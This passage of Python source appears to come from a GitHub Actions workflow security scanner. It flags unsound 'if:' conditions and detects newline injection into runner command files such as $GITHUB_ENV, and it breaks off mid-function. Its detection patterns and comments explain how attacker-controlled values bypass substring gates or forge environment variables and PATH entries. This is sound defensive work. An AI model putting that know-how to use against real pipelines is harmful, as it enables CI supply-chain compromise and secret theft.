def _status_atom(text: str):
    """True/False/None for one operand, evaluated at after-failure time.

    The condition is evaluated as if an earlier step had failed and the run
    was not cancelled: ``always()``=true, ``failure()``=true,
    ``success()``=false, ``cancelled()``=false. Literals follow GitHub
    truthiness (numbers, ``null``, quoted strings); anything else is unknown.
    """
    low = " ".join(_normalize_status_calls(
        _strip_outer_parens(text)).split()).lower()
    if low == "always()":
        return True
    if low == "cancelled()":
        return False
    if low == "success()":
        return False
    if low == "failure()":
        return True
    if low == "true":
        return True
    if low == "false":
        return False
    if low == "null":
        return False
    if _NUMBER_RE.fullmatch(low):
        try:
            return float(low) != 0
        except ValueError:
            return None
    if low[:1] in ("'", '"') and _skip_quoted(low, 0) == len(low):
        return len(low) > 2  # GitHub truthiness: non-empty string
    return None


def _apply_status_op(kind: str, left, right):
    if kind == "&&":
        if left is False or right is False:
            return False
        if left is True and right is True:
            return True
        return None
    if kind == "||":
        if left is True or right is True:
            return True
        if left is False and right is False:
            return False
        return None
    if kind == "==":
        return None if left is None or right is None else left == right
    if kind == "!=":
        return None if left is None or right is None else left != right
    if kind in (">", "<", ">=", "<="):
        if left is None or right is None:
            return None
        return {">": left > right, "<": left < right,
                ">=": left >= right, "<=": left <= right}[kind]
    return None


def _eval_status_tree(node: tuple):
    """Iterative post-order evaluation (deep hostile chains must not crash)."""
    stack: list[tuple[tuple, bool]] = [(node, False)]
    values: list = []
    while stack:
        n, expanded = stack.pop()
        kind = n[0]
        if kind == "leaf":
            values.append(_status_atom(n[1]))
        elif kind == "not":
            if not expanded:
                stack.append((n, True))
                stack.append((n[1], False))
            else:
                value = values.pop()
                values.append(None if value is None else not value)
        else:
            if not expanded:
                stack.append((n, True))
                stack.append((n[2], False))
                stack.append((n[1], False))
            else:
                right = values.pop()
                left = values.pop()
                values.append(_apply_status_op(kind, left, right))
    return values[-1] if values else None


def _mentions_status(body: str) -> bool:
    return any(name in _STATUS_FUNCS
               for name, _args, _start in _iter_condition_calls(body))


def _after_failure_condition(body: str) -> bool:
    """Whether the condition can run after an earlier failure.

    The body is unwrapped from fully enclosing parentheses first, so
    ``(always() == false)`` evaluates like ``always() == false``, then the
    outermost paren level is evaluated (groups are opaque operands whose
    status calls are normalized). A statically true result (``always()``,
    ``!cancelled()``, ``cancelled() == false``, ``if: true``) is capable; an
    unknown result counts only when a status function is mentioned
    (``always() && <ctx>``). A plain ``github.ref == ...`` condition is not
    pulled in.
    """
    levels = _condition_levels(_strip_outer_parens(body))
    value = _eval_status_tree(
        _build_expr_tree(levels[-1] if levels else []))
    if value is True:
        return True
    return value is not False and _mentions_status(body)


def _after_failure_label(body: str) -> str:
    low = " ".join(body.split()).lower()
    if "always()" in low:
        return "always()"
    if "!cancelled()" in low or "! cancelled()" in low:
        return "!cancelled()"
    if "failure()" in low:
        return "failure()"
    if "cancelled()" in low:
        return "cancelled() == false"
    return "a truthy condition"


def _condition_body(raw) -> str:
    """Expression text of an ``if:`` value, without a single ``${{ }}`` wrapper.

    Unquoted YAML ``true``/``false`` arrive as booleans and numbers as ints;
    both are coerced to their expression spelling so ``if: true`` and
    ``if: 1`` are still recognized with GitHub's truthiness.
    """
    if isinstance(raw, bool):
        return "true" if raw else "false"
    if isinstance(raw, (int, float)):
        return str(raw)
    if not isinstance(raw, str):
        return ""
    text = raw.strip()
    if not text:
        return ""
    if len(text) > _MAX_CONDITION_CHARS:
        text = text[:_MAX_CONDITION_CHARS]
    if text.startswith("${{"):
        end = _expr_close(text, 0)
        if end > 0 and not text[end + 2:].strip():
            return text[3:end].strip()
    return text


def _effective_write_scopes(doc, job_def: dict) -> list[str]:
    """Job-level permissions override workflow-level ones, like GitHub."""
    perms = job_def.get("permissions")
    if perms is None:
        perms = doc.get("permissions")
    if perms == "write-all":
        return ["write-all"]
    if isinstance(perms, dict):
        return _repo_write_scopes(perms)
    return []


def _job_privilege_reasons(doc, job_name: str, job_def: dict) -> list[str]:
    """Why work gated by a condition in this job is privileged."""
    reasons: list[str] = []
    scopes = _effective_write_scopes(doc, job_def)
    if scopes:
        reasons.append(f"job has write permissions: {','.join(scopes)}")
    if job_def.get("environment") is not None:
        reasons.append("environment-gated job")
    triggers = _get_triggers(doc)
    if "release" in triggers:
        reasons.append("release trigger")
    push = triggers.get("push")
    if isinstance(push, dict) and push.get("tags"):
        reasons.append("tag push trigger")
    for label in (_as_str(doc.get("name")).strip(), job_name,
                  _as_str(job_def.get("name")).strip()):
        if label and _CACHE_PRIVILEGED_NAME_RE.search(label):
            reasons.append(f"release/publish/deploy-like name: {_clip(label)}")
            break
    return reasons


def _step_secret_text(step: dict) -> str:
    return " ".join((
        _as_str(step.get("run")),
        _canonical_json(step.get("env")),
        _canonical_json(step.get("with")),
    ))


def _step_uses_secrets(step: dict) -> bool:
    return bool(_SECRET_ACCESS_RE.search(_step_secret_text(step)))


def _step_privilege_reasons(step: dict) -> list[str]:
    """Why work gated by a condition on this step is privileged."""
    reasons: list[str] = []
    for label in (_as_str(step.get("name")).strip(),
                  _as_str(step.get("uses")).strip()):
        if label and _CACHE_PRIVILEGED_NAME_RE.search(label):
            reasons.append(f"release/publish/deploy-like step: {_clip(label)}")
            break
    if _step_uses_secrets(step):
        reasons.append("step uses secrets")
    return reasons


def _step_after_failure_facts(step: dict) -> list[str]:
    """What makes running this step after a failure risky."""
    facts: list[str] = []
    if _step_uses_secrets(step):
        facts.append("uses secrets")
    if _UPLOAD_ARTIFACT_RE.match(_as_str(step.get("uses")).strip()):
        facts.append("uploads artifacts")
    return facts


def _merge_condition_reason(reasons: dict, key: tuple, severity: str,
                            text: str) -> None:
    """Merge one rule reason into a condition's reason map (highest severity wins)."""
    entry = reasons.get(key)
    if entry is None:
        reasons[key] = {"severity": severity, "texts": [text]}
        return
    if _SEV_ORDER[severity] < _SEV_ORDER[entry["severity"]]:
        entry["severity"] = severity
    if text not in entry["texts"]:
        entry["texts"].append(text)


def _condition_reasons(body: str, privilege: list[str], *, is_step: bool,
                       env_gated: bool, step_facts: list[str]) -> dict:
    """All unsound-condition rules that fire for one ``if:`` expression.

    Keyed by (rule, vector) so a vector is counted once even when several
    rules see it; severities merge upward.
    """
    reasons: dict = {}
    privileged = bool(privilege)
    calls = list(_iter_condition_calls(body))
    parts = _condition_operands(body)
    levels = _condition_levels(body)

    # 1. contains()/startsWith()/endsWith() over attacker-controlled context.
    substring: dict[str, set[str]] = {}
    for name, args, _start in calls:
        if name not in _SUBSTRING_FUNCS:
            continue
        for ctx in _untrusted_condition_contexts(args):
            substring.setdefault(ctx, set()).add(_SUBSTRING_NAMES[name])
    for ctx in sorted(substring):
        funcs = "/".join(sorted(substring[ctx]))
        _merge_condition_reason(
            reasons, ("substring", ctx),
            "HIGH" if privileged else "MEDIUM",
            f"{funcs}() over attacker-controlled {ctx}: a substring test is "
            "bypassable (a branch/tag/input like 'release-evil' satisfies "
            "contains(..., 'release')), so it cannot gate privileged work")

    # 2. `cond && a || b` ternary precedence bug in the condition itself.
    if _ternary_bug(levels):
        _merge_condition_reason(
            reasons, ("ternary",), "MEDIUM",
            "ternary-style `cond && a || b`: when `a` is falsy the `|| b` "
            "fallback wins even if `cond` is true (GitHub expressions have no "
            "ternary operator), so the fallback can select a different value")

    # 3. After-failure conditions on a step with secrets/artifacts. The
    # condition is evaluated at after-failure time, so always(),
    # !cancelled(), cancelled() == false and if: true all count, while
    # always() == false does not.
    if is_step and step_facts and _after_failure_condition(body):
        _merge_condition_reason(
            reasons, ("always",), "MEDIUM",
            f"{_after_failure_label(body)} runs this step after earlier "
            f"failures even though it {', '.join(step_facts)}: failed or "
            "partially-trusted steps can leave untrusted state behind")

    # 4. == on attacker-controlled values as a privilege gate. An
    # environment-gated job is not flagged: the environment's protection
    # rules are the actual gate, not the comparison.
    if not env_gated:
        equalities: set[str] = set()
        for p, (_chunk, op, _depth) in enumerate(parts):
            if op != "==":
                continue
            right = parts[p + 1][0] if p + 1 < len(parts) else ""
            equalities.update(
                _untrusted_condition_contexts(parts[p][0] + " " + right))
        for ctx in sorted(equalities):
            if privileged:
                _merge_condition_reason(
                    reasons, ("equality", ctx), "MEDIUM",
                    f"== comparison of attacker-controlled {ctx} decides "
                    "privilege: equality on a mutable untrusted value is "
                    "weaker than a protected-branch/environment check")
    return reasons


def _condition_entry(entries: dict, path: str, job: str, step_index: int) -> dict:
    key = (path, job, step_index)
    entry = entries.get(key)
    if entry is None:
        entry = entries[key] = {"condition": "", "privilege": [], "reasons": {}}
    return entry


def _store_condition(entries: dict, path: str, job: str, step_index: int,
                     body: str, privilege: list[str], reasons: dict) -> None:
    if not reasons:
        return
    entry = _condition_entry(entries, path, job, step_index)
    if body and not entry["condition"]:
        entry["condition"] = body
    if privilege and not entry["privilege"]:
        entry["privilege"] = list(dict.fromkeys(privilege))
    for key, value in reasons.items():
        merged = entry["reasons"].get(key)
        if merged is None:
            entry["reasons"][key] = {"severity": value["severity"],
                                    "texts": list(value["texts"])}
            continue
        if _SEV_ORDER[value["severity"]] < _SEV_ORDER[merged["severity"]]:
            merged["severity"] = value["severity"]
        for text in value["texts"]:
            if text not in merged["texts"]:
                merged["texts"].append(text)


def _collect_value_ternaries(entries: dict, value, label: str, path: str,
                             job: str, step_index: int) -> None:
    """Record meaning-changing ternaries in env:/with: values at one location.

    Only a ``cond && a || b`` whose operands read a secret or an
    attacker-controlled context is kept: then the fallback can select a
    different security-relevant value, not just a different string.
    """
    for key, raw in _as_dict(value).items():
        if not isinstance(raw, str) or not raw or len(raw) > _MAX_CONDITION_CHARS:
            continue
        levels = _condition_levels(raw)
        if not _ternary_bug(levels):
            continue
        # Only when the middle or fallback operand can carry a different
        # security-relevant value -- a secret in just the *condition* does
        # not make the fallback meaningful (secrets.COND && 'a' || 'b').
        selected = _ternary_selected_text(levels)
        if not (_untrusted_condition_contexts(selected)
                or _SECRET_ACCESS_RE.search(selected)):
            continue
        entry = _condition_entry(entries, path, job, step_index)
        label_key = _clip(f"{label} {key}")
        _merge_condition_reason(
            entry["reasons"], ("ternary-value", label_key), "MEDIUM",
            f"ternary in {label_key}: the `|| fallback` wins when the middle "
            "operand is falsy, so it can select a different value than intended")


def _check_unsound_conditions(docs: dict[str, dict]) -> list[dict]:
    """Flag if: conditions that are not sound security gates (PW-COND-*).

    One finding per condition location (job or step), merging every rule that
    fires:
    - contains()/startsWith()/endsWith() over attacker-controlled context
      (HIGH when it gates privileged work, MEDIUM otherwise);
    - ``cond && a || b`` ternary precedence bugs (MEDIUM);
    - always()/!cancelled() on a step that uses secrets or uploads artifacts
      (MEDIUM);
    - == comparisons of attacker-controlled values as a privilege gate
      (MEDIUM; environment-gated jobs are not flagged).

    PW-09 owns dangerous contexts in run:/env: and PW-I5 owns secret
    exposure; this family owns the if: sink. A step can carry one finding
    from each, but within this family a vector is never counted twice.
    """
    entries: dict[tuple[str, str, int], dict] = {}
    for path in sorted(docs):
        doc = _as_dict(docs[path])
        _collect_value_ternaries(entries, doc.get("env"), "workflow env",
                                 path, "", -1)
        for job_name, job_def in _iter_jobs(doc):
            env_gated = job_def.get("environment") is not None
            job_priv = _job_privilege_reasons(doc, job_name, job_def)
            job_body = _condition_body(job_def.get("if"))
            if job_body:
                # A job-level condition also gates every step in the job.
                priv = list(dict.fromkeys(job_priv + [
                    reason for _idx, step in _iter_steps(job_def)
                    for reason in _step_privilege_reasons(step)]))
                _store_condition(
                    entries, path, job_name, -1, job_body, priv,
                    _condition_reasons(job_body, priv, is_step=False,
                                       env_gated=env_gated, step_facts=[]))
            _collect_value_ternaries(entries, job_def.get("env"), "job env",
                                     path, job_name, -1)
            # Reusable-workflow jobs carry with:/secrets: instead of steps.
            _collect_value_ternaries(entries, job_def.get("with"), "job with",
                                     path, job_name, -1)
            _collect_value_ternaries(entries, job_def.get("secrets"),
                                     "job secrets", path, job_name, -1)
            for idx, step in _iter_steps(job_def):
                step_body = _condition_body(step.get("if"))
                if step_body:
                    priv = list(dict.fromkeys(
                        job_priv + _step_privilege_reasons(step)))
                    _store_condition(
                        entries, path, job_name, idx, step_body, priv,
                        _condition_reasons(
                            step_body, priv, is_step=True,
                            env_gated=env_gated,
                            step_facts=_step_after_failure_facts(step)))
                _collect_value_ternaries(entries, step.get("env"), "step env",
                                         path, job_name, idx)
                _collect_value_ternaries(entries, step.get("with"), "step with",
                                         path, job_name, idx)

    ordered = sorted(entries.items(),
                     key=lambda kv: (kv[0][0], kv[0][1], kv[0][2]))
    findings: list[dict] = []
    for i, ((path, job, step_index), entry) in enumerate(
            ordered[:_MAX_CONDITION_FINDINGS], 1):
        reasons = entry["reasons"]
        severity = min((r["severity"] for r in reasons.values()),
                       key=lambda s: _SEV_ORDER[s])
        if not job:
            location = path
        else:
            location = (f"{path}::{_clip(job)}"
                        + (f"::step[{step_index}]" if step_index >= 0 else ""))
        ordered_reasons = sorted(reasons.items())
        texts = [text for _key, value in ordered_reasons
                 for text in value["texts"]]
        description = ("An expression used as a security decision is not "
                       "sound. " + "  ".join(texts))
        condition = entry["condition"]
        evidence_parts = []
        if condition:
            evidence_parts.append(f"condition={_expr_display(condition)}")
        if entry["privilege"]:
            evidence_parts.append(
                f"privileged=[{'; '.join(_clip(r, 300) for r in entry['privilege'])}]")
        evidence_parts.append(
            "reasons=" + ",".join(_clip(":".join(str(p) for p in key), 300)
                                  for key, _value in ordered_reasons))
        findings.append(_finding(
            f"PW-COND-{i:03d}", severity, "script-injection",
            f"Unsound condition: {location}",
            description[:_MAX_CONDITION_TEXT_CHARS], location,
            "  ".join(evidence_parts)))
    if len(ordered) > _MAX_CONDITION_FINDINGS:
        findings[-1]["evidence"] += (
            f"  (finding cap {_MAX_CONDITION_FINDINGS} reached: "
            f"{len(ordered) - _MAX_CONDITION_FINDINGS} more not reported)")
    return findings


# ── workflow command file injection: $GITHUB_ENV / $GITHUB_OUTPUT / $GITHUB_PATH ─
#
# A run: block that writes to the runner's per-step command files turns its own
# text into runner state for every later step. GitHub substitutes ${{ ... }}
# before the shell runs, so a newline in an attacker-controlled value becomes a
# new NAME=value line -- arbitrary env vars, PATH entries or step/job outputs.
# This family owns that write sink; PW-09 owns generic run: interpolation and
# PW-I5 owns secret exposure, so a step can carry one finding from each family
# but no vector is repeated inside PW-WCMD.

_WCMD_TARGETS = ("GITHUB_ENV", "GITHUB_OUTPUT", "GITHUB_PATH")
_WCMD_TARGETS_SET = frozenset(_WCMD_TARGETS)
_WCMD_TARGET_LABEL = {
    "GITHUB_ENV": "$GITHUB_ENV",
    "GITHUB_OUTPUT": "$GITHUB_OUTPUT",
    "GITHUB_PATH": "$GITHUB_PATH",
    "SET-ENV": "::set-env::",
    "SET-OUTPUT": "::set-output::",
}
_WCMD_TARGET_RANK = {
    name: rank for rank, name in enumerate(
        _WCMD_TARGETS + ("SET-ENV", "SET-OUTPUT"))}
_WCMD_ALT = "|".join(_WCMD_TARGETS)
# $NAME, ${NAME}, $env:NAME, ${env:NAME} (PowerShell) and %NAME% (cmd).
# Case-insensitive: the Windows runner treats env names that way.
_WCMD_REF_RE = re.compile(
    r"(?:\$\{?(?:env:)?(" + _WCMD_ALT + r")\}?"
    r"|%(" + _WCMD_ALT + r")%)(?![A-Za-z0-9_])",
    re.IGNORECASE,
)
# <<DELIM / <<-DELIM / <<'DELIM'; <<< is a here-string, not a heredoc.
_HEREDOC_OPEN_RE = re.compile(
    r"<<(-?)(?!<)\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]{0,100})\2")
_WCMD_ASSIGN_RE = re.compile(r"^\s*(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)=")
_WCMD_TEE_RE = re.compile(r"(?:^|[\s;&|(])tee(?:\s|$)")
_WCMD_DEPRECATED_RE = re.compile(
    r"::set-(env|output)\s+name=([^:\n]{0,200})::", re.IGNORECASE)
_WCMD_OUTPUT_NAME_RE = re.compile(
    r"(?:^|[\s\"'])([A-Za-z_][A-Za-z0-9_-]{0,100})(?:=|<<)")
# NAME<<DELIM lines of the multiline command-file form (the delimiter is the
# only thing that can end the value, so a random one contains any newline).
_WCMD_MULTILINE_OPEN_RE = re.compile(
    r"([A-Za-z_][A-Za-z0-9_]*)<<(-?)\s*(['\"]?)([^\s'\"]{1,200})\3")
# needs.<job>.outputs.<name> / steps.<id>.outputs.<name>, dotted or bracketed.
_WCMD_NEEDS_REF_RE = re.compile(
    r"\bneeds\s*(?:\.\s*([A-Za-z0-9_-]+)|\[\s*['\"]([^'\"\n]{1,200})['\"]\s*\])"
    r"\s*(?:\.\s*outputs|\[\s*['\"]outputs['\"]\s*\])"
    r"\s*(?:\.\s*([A-Za-z0-9_-]+)|\[\s*['\"]([^'\"\n]{1,200})['\"]\s*\])",
    re.IGNORECASE,
)
_WCMD_STEPS_REF_RE = re.compile(
    r"\bsteps\s*(?:\.\s*([A-Za-z0-9_-]+)|\[\s*['\"]([^'\"\n]{1,200})['\"]\s*\])"
    r"\s*(?:\.\s*outputs|\[\s*['\"]outputs['\"]\s*\])"
    r"\s*(?:\.\s*([A-Za-z0-9_-]+)|\[\s*['\"]([^'\"\n]{1,200})['\"]\s*\])",
    re.IGNORECASE,
)
_MAX_WCMD_FINDINGS = 100
_MAX_WCMD_TEXT_CHARS = 1200
_MAX_WCMD_REASON_CHARS = 800
# Bounds that keep a hostile run: block linear: one write vector rescans at
# most this much value text, one command group yields at most this many write
# vectors, one vector keeps at most this many reasons, and a brace group's
# accumulated text is capped.
_MAX_WCMD_VALUE_CHARS = 4096
_MAX_WCMD_WRITES_PER_GROUP = 8
_MAX_WCMD_REASONS = 20
_MAX_WCMD_HEREDOC_OPENERS = 4
_MAX_WCMD_BRACE_CHARS = 8192


def _strip_shell_comment(line: str) -> str:
    """Drop a trailing ``#`` comment (outside quotes), quote-aware and linear."""
    if "#" not in line:
        return line
    quote = None
    i, n = 0, len(line)
    while i < n:
        ch = line[i]
        if quote:
            if ch == quote:
                if quote == "'" and i + 1 < n and line[i + 1] == "'":
                    i += 2
                    continue
                quote = None
            elif ch == "\\" and quote == '"':
                i += 1
        elif ch in ("'", '"'):
            quote = ch
        elif ch == "#" and (i == 0 or line[i - 1].isspace()):
            return line[:i]
        i += 1
    return line


def _shell_split_spans(text: str,
                       seps: tuple[str, ...]) -> list[tuple[str, int]]:
    """(part, start offset) split on top-level separators, quote-aware.

    The offset lets callers attribute line-scoped facts (a heredoc opener) to
    the command group that owns them.
    """
    if not any(sep in text for sep in seps):
        return [(text, 0)]
    parts: list[tuple[str, int]] = []
    buf: list[str] = []
    start = 0
    quote = None
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if quote:
            buf.append(ch)
            if ch == quote:
                if quote == "'" and i + 1 < n and text[i + 1] == "'":
                    buf.append(text[i + 1])
                    i += 2
                    continue
                quote = None
            elif ch == "\\" and quote == '"' and i + 1 < n:
                buf.append(text[i + 1])
                i += 2
                continue
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            buf.append(ch)
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            buf.append(ch)
            buf.append(text[i + 1])
            i += 2
            continue
        for sep in seps:
            if text.startswith(sep, i):
                parts.append(("".join(buf), start))
                buf = []
                i += len(sep)
                start = i
                break
        else:
            buf.append(ch)
            i += 1
    parts.append(("".join(buf), start))
    return parts


def _shell_split(text: str, seps: tuple[str, ...]) -> list[str]:
    return [part for part, _start in _shell_split_spans(text, seps)]


def _strip_single_quoted(text: str) -> str:
    """Text with single-quoted spans removed (the shell never expands them).

    Double-quoted spans are kept: the shell expands variables inside them.
    Removed spans become spaces so tokens on either side cannot merge. Linear.
    """
    if "'" not in text:
        return text
    parts = []
    i, n = 0, len(text)
    start = 0
    while i < n:
        ch = text[i]
        if ch == "'":
            parts.append(text[start:i])
            i += 1
            while i < n:
                if text[i] == "'":
                    if i + 1 < n and text[i + 1] == "'":
                        i += 2
                        continue
                    i += 1
                    break
                i += 1
            start = i
        elif ch == "\\":
            i += 2
        else:
            i += 1
    parts.append(text[start:])
    return " ".join(parts)


def _has_shell_brace(text: str, brace: str) -> bool:
    """True for an unquoted ``{``/``}`` that is a shell group, not ``${{ }}``."""
    if brace not in text:
        return False
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch in ("'", '"'):
            i = _skip_quoted(text, i)
        elif ch == "$" and text.startswith("${{", i):
            end = _expr_close(text, i)
            i = end + 2 if end >= 0 else n
        elif ch == "\\":
            i += 2
        elif ch == brace:
            return True
        else:
            i += 1
    return False


def _iter_heredoc_lines(run: str):
    """Yield (logical command line, [(delimiter_quoted, body, opener offset)]).

    Backslash-newline continuations are joined first (shell semantics: the
    pair disappears), then heredoc bodies are consumed as data. Only a ``<<``
    outside quotes opens a heredoc, and body lines are never yielded as
    commands.
    """
    lines = run.splitlines()
    i, n = 0, len(lines)
    while i < n:
        line = lines[i]
        i += 1
        while line.endswith("\\") and i < n:
            line = line[:-1] + lines[i]
            i += 1
        line = _strip_shell_comment(line)
        bodies: list[tuple[bool, str, int]] = []
        spans = list(_unquoted_spans(line))
        for m in _HEREDOC_OPEN_RE.finditer(line):
            if not any(start <= m.start() < end for start, end in spans):
                continue
            strip_tabs = bool(m.group(1))
            quoted = bool(m.group(2))
            delim = m.group(3)
            body = []
            while i < n:
                candidate = lines[i]
                i += 1
                if (candidate.lstrip("\t") if strip_tabs else candidate) == delim:
                    break
                body.append(candidate)
            bodies.append((quoted, "\n".join(body), m.start()))
        yield line, bodies


def _wcmd_writes(stage: str) -> list[tuple[str, int, int, bool]]:
    """(target, ref start, ref end, via_tee) writes in one simple command.

    Jumps between ``$GITHUB_*`` matches with the regex engine instead of
    walking every character, and looks at a bounded window before each match
    for the redirect/tee operand, so a hostile stage stays linear. Only the
    first target after a redirect is its operand; ``>> "$GITHUB_ENV"`` counts,
    ``>> "log-$GITHUB_ENV"`` does not.
    """
    writes = []
    tee_match = _WCMD_TEE_RE.search(stage)
    tee_pos = tee_match.start() if tee_match else -1
    i, n = 0, len(stage)
    while i < n and len(writes) < _MAX_WCMD_WRITES_PER_GROUP:
        m = _WCMD_REF_RE.search(stage, i)
        if not m:
            break
        window = stage[max(0, m.start() - 64):m.start()]
        # A path suffix ($GITHUB_ENV.tmp, ${GITHUB_ENV}/x) is a different file,
        # not the command file the runner reads.
        if stage[m.end():m.end() + 1] in (".", "/", "-"):
            i = m.end()
            continue
        # The ref is the redirect operand when only whitespace/quotes separate
        # it from the last `>`. A tee anywhere earlier in the stage makes it a
        # tee operand instead.
        if window.rstrip(" \t\"'").endswith(">"):
            writes.append(((m.group(1) or m.group(2)).upper(),
                           m.start(), m.end(), False))
        elif 0 <= tee_pos < m.start():
            writes.append(((m.group(1) or m.group(2)).upper(),
                           m.start(), m.end(), True))
        i = m.end()
    return writes


def _wcmd_output_names(value: str) -> list[str]:
    """Output names assigned by ``name=value`` or ``name<<delim`` lines.

    Literal ``\\n``/``\\r``/``\\t`` escapes in a printf format are boundaries
    too: ``printf "a=1\\nb=2\\n"`` writes two output lines.
    """
    value = re.sub(r"\\[nrt]", " ", value)
    names, seen = [], set()
    for m in _WCMD_OUTPUT_NAME_RE.finditer(value):
        name = m.group(1)
        if name not in seen:
            seen.add(name)
            names.append(name)
    return names


def _wcmd_random_delimiter(token: str, tainted: set[str]) -> bool:
    """A delimiter an attacker cannot forge from a value: dynamic or long."""
    if not token:
        return False
    if token.startswith("$") or "`" in token:
        if _dangerous_contexts(token):
            return False
        return not (_shell_var_refs(token) & tainted)
    # A constant like EOF can be typed into a value; require some entropy.
    return len(token) >= 16 and any(c.isdigit() for c in token)


def _heredoc_contained_refs(value: str, tainted: set[str]) -> set[str]:
    """Shell vars expanded only inside a random-delimiter multiline block.

    The documented multiline form is::

        DELIM=$(openssl rand -hex 16)
        echo "NAME<<$DELIM" >> "$GITHUB_ENV"
        echo "$VALUE"
        echo "$DELIM" >> "$GITHUB_ENV"

    The random delimiter ends the value, so any newline in ``$VALUE`` is
    contained -- this is the one form where expanding a tainted variable into
    a command file is safe. Constant delimiters are not accepted (the value
    could contain them). Refs expanded outside such a block stay flagged.
    """
    lines = value.splitlines()
    openers: list[tuple[int, str]] = []
    for idx, line in enumerate(lines):
        for m in _WCMD_MULTILINE_OPEN_RE.finditer(line):
            if _wcmd_random_delimiter(m.group(4), tainted):
                openers.append((idx, m.group(4)))
                if len(openers) >= _MAX_WCMD_HEREDOC_OPENERS:
                    break
        if len(openers) >= _MAX_WCMD_HEREDOC_OPENERS:
            break
    if not openers:
        return set()
    ranges = []
    for open_idx, delim in openers:
        for close_idx in range(len(lines) - 1, open_idx, -1):
            if delim in lines[close_idx]:
                ranges.append((open_idx, close_idx))
                break
    if not ranges:
        return set()
    inside: set[str] = set()
    outside: set[str] = set()
    for idx, line in enumerate(lines):
        refs = _shell_var_refs(_strip_single_quoted(line))
        bucket = inside if any(a < idx < b for a, b in ranges) else outside
        bucket.update(refs)
    return inside - outside


def _output_consumer_privileges(doc: dict):
    """Consumer privilege per producer output.

    Returns ``(job_consumers, step_consumers)``:
    ``job_consumers[job][name]`` and ``step_consumers[(job, step_id)][name]``
    map an output to the privilege reasons of the work that reads it (an
    unprivileged consumer records ``[]``, so "consumed" and "not consumed"
    stay distinguishable). ``needs.<job>.outputs.<name>`` consumers are also
    resolved through the producing job's ``outputs:`` remapping.
    """
    job_consumers: dict[str, dict[str, list[str]]] = {}
    step_consumers: dict[tuple[str, str], dict[str, list[str]]] = {}
    job_outputs: dict[str, dict[str, tuple[str, str]]] = {}
    for job_name, job_def in _iter_jobs(doc):
        remap = {}
        for name, ref in _as_dict(job_def.get("outputs")).items():
            for m in _WCMD_STEPS_REF_RE.finditer(_as_str(ref)):
                remap[str(name)] = (m.group(1) or m.group(2),
                                    m.group(3) or m.group(4))
                break
        job_outputs[job_name] = remap

    def record(mapping: dict, name: str, reasons: list[str]) -> None:
        bucket = mapping.setdefault(name, [])
        for reason in reasons:
            if reason not in bucket:
                bucket.append(reason)

    for job_name, job_def in _iter_jobs(doc):
        job_priv = _job_privilege_reasons(doc, job_name, job_def)
        texts = [(
            _canonical_json({k: v for k, v in job_def.items()
                             if k not in ("steps", "outputs")}),
            job_priv,
        )]
        for _idx, step in _iter_steps(job_def):
            texts.append((_canonical_json(step),
                          job_priv + _step_privilege_reasons(step)))
        for text, priv in texts:
            for m in _WCMD_NEEDS_REF_RE.finditer(text):
                producer = m.group(1) or m.group(2)
                name = m.group(3) or m.group(4)
                record(job_consumers.setdefault(producer, {}), name, priv)
                mapped = job_outputs.get(producer, {}).get(name)
                if mapped:
                    record(step_consumers.setdefault(
                        (producer, mapped[0]), {}), mapped[1], priv)
            for m in _WCMD_STEPS_REF_RE.finditer(text):
                record(step_consumers.setdefault(
                    (job_name, m.group(1) or m.group(2)), {}),
                    m.group(3) or m.group(4), priv)
    return job_consumers, step_consumers


def _wcmd_base_severity(target: str, direct: bool) -> str:
    if target in ("GITHUB_ENV", "GITHUB_PATH"):
        return "HIGH" if direct else "MEDIUM"
    if target == "GITHUB_OUTPUT":
        # An output only matters through a consumer; the privilege reason in
        # _check_workflow_command_injection raises this to HIGH when proven.
        return "MEDIUM"
    return "MEDIUM" if target == "SET-ENV" else "LOW"


def _collect_wcmd_vectors(run: str,
                          env_taint: dict[str, str]) -> dict[str, dict]:
    """Write vectors in one run: block -> {target: {reasons, names}}.

    Each command group is split once; every stage is scanned once by
    ``_wcmd_writes`` and at most ``_MAX_WCMD_WRITES_PER_GROUP`` values are
    re-scanned, so the whole block stays linear in its length.
    """
    vectors: dict[str, dict] = {}
    # None means "assigned a safe value", which shadows outer env taint.
    local: dict[str, Optional[str]] = {}

    def vector(target: str) -> dict:
        return vectors.setdefault(target, {"reasons": {}, "names": []})

    def add_reason(target: str, key: tuple, severity: str, text: str) -> None:
        reasons = vector(target)["reasons"]
        entry = reasons.get(key)
        if entry is None:
            if len(reasons) >= _MAX_WCMD_REASONS:
                return
            reasons[key] = {"severity": severity, "texts": [text]}
            return
        if _SEV_ORDER[severity] < _SEV_ORDER[entry["severity"]]:
            entry["severity"] = severity
        if text not in entry["texts"]:
            entry["texts"].append(text)

    def source_of(ref: str) -> Optional[str]:
        if ref in _WCMD_TARGETS_SET:
            return None
        if ref in local:
            return local[ref]
        return env_taint.get(ref)

    def expression_env_refs(text: str) -> set[str]:
        refs: set[str] = set()
        for expr in _iter_expressions(text):
            refs.update(_ENV_CTX_REF_RE.findall(expr))
        return refs

    def consider(target: str, value: str, shell_text: str) -> None:
        # One write vector never rescans unbounded value text: a hostile line
        # can repeat a target thousands of times, so each capped write is
        # analysed over a bounded window (the whole stage for real workflows).
        value = value[:_MAX_WCMD_VALUE_CHARS]
        shell_text = shell_text[:_MAX_WCMD_VALUE_CHARS]
        for ctx in _dangerous_contexts(value):
            add_reason(target, ("direct", ctx),
                       _wcmd_base_severity(target, True), f"direct:{ctx}")
        refs = _shell_var_refs(_strip_single_quoted(shell_text))
        refs.update(expression_env_refs(value))
        tainted = {k for k, v in local.items() if v} | set(env_taint)
        contained = _heredoc_contained_refs(value, tainted)
        for ref in sorted(refs):
            src = source_of(ref)
            if src and ref not in contained:
                add_reason(target, ("indirect", ref),
                           _wcmd_base_severity(target, False),
                           f"indirect:{ref} (from {src})")
        if target in ("GITHUB_OUTPUT", "SET-OUTPUT"):
            names = vector(target)["names"]
            for name in _wcmd_output_names(value):
                if name not in names:
                    names.append(name)

    # Brace groups can span lines; state persists across the whole block.
    brace_parts: list[str] = []
    brace_chars = 0
    brace_open = False
    for line, bodies in _iter_heredoc_lines(run):
        group_writes = 0
        for group, gstart in _shell_split_spans(line, ("&&", "||", ";")):
            gend = gstart + len(group)
            if brace_open and brace_chars + len(group) <= _MAX_WCMD_BRACE_CHARS:
                brace_parts.append(group)
